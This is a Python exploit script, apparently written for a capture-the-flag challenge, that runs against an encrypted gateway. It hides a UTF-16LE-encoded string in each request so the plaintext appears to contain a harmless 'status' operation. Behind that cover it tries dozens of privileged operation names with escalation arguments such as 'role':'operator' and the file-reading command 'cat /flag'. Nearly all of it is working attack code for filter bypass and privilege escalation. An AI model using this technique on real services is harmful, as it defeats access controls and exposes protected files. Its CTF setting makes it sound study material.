#!/usr/bin/env python3
"""Session-3: MISS-list op names (activate/claim/phrase variants etc.) with rich args via UTF-16 bypass."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

BURIED = "漢≰∺瑳瑡獵"  # UTF-16LE bytes: "op":"status  + closing quote
NAMES = ["activate","activation","activate_operator","operator_activate","activate_operator_access",
 "enrollment","enroll_operator","onboard","register_operator","verify_operator","operator_verify",
 "confirm_operator","claim","claim_operator","redeem_operator","invite_operator","accept_invite",
 "approve_operator","request_approval","approval_request","escalation_request","elevation_request",
 "grant_operator_access","issue_access","mint_access","create_access","operator_passcode","otp",
 "token_exchange","exchange_token","get_in","getin","enter_gateway","get_inside","read_whats_on_the_box",
 "operator_s_access","get_operator_s_access","grab_operator_access","take_operator_access",
 "steal_operator_access","read_whats_on_box","whats_in_the_box","what_is_in_the_box",
 "read_what_is_in_the_box","read_on_box","readonbox","box_read_access","access_the_box","get_box_access",
 "operator_access_get","acquire_operator_access","obtain_operator_access","elevate_operator",
 "read_only_mode","readonly_mode","read_only_bypass","readonly_bypass","everything_real","real","real_op",
 "actual_status","black_box","black-box","get_operator","get_operator_access","operator_access_grant",
 "grant_operator","operator_grant","operator_clearance","clearance","operator_privilege","privilege",
 "access_operator","operator_scope","operator_level"]
ARGS = {"channel":"oa","role":"operator","scope":"operator","access":"oa","level":"oa","typ":"operator",
 "type":"operator","as":"operator","operator":True,"user":"operator","name":"operator","who":"operator",
 "identity":"operator","principal":"operator","grant":"operator","to":"oa","target":"oa","mode":"operator",
 "path":"/flag","file":"/flag","filename":"/flag","cmd":"cat /flag","command":"cat /flag","q":"flag",
 "metric":"flag","id":"flag","key":"flag","node":"tele-a1","host":"tele-a1","data":"flag","text":"flag",
 "dir":"/","root":"/","pattern":"*","reason":"incident review","purpose":"incident review",
 "code":"operator","passcode":"operator","token":"operator","secret":"operator"}

def call_utf16(g, op, args):
    obj = {"op": op, "args": args, "_": BURIED}
    s = json.dumps(obj, separators=(",",":"), ensure_ascii=False)
    pt = s.encode("utf-16-le")
    assert b'"op":"status"' in pt
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv),
           "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:200]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"])).decode()[:300]

def main():
    g = gw.Gateway(); g.boot()
    hits = 0
    for i, name in enumerate(NAMES):
        try:
            st, body = call_utf16(g, name, ARGS)
        except Exception as e:
            print("EXC", name, repr(e)[:70], flush=True); time.sleep(1.2); continue
        if not (st == 400 and "bad envelope" in body):
            hits += 1; print("HIT", name, "=>", st, body[:300], flush=True)
        time.sleep(0.45)
        if (i+1) % 20 == 0:
            print("progress", i+1, "/", len(NAMES), "hits", hits, flush=True)
    print("DONE", len(NAMES), "hits", hits, flush=True)

if __name__ == '__main__':
    main()
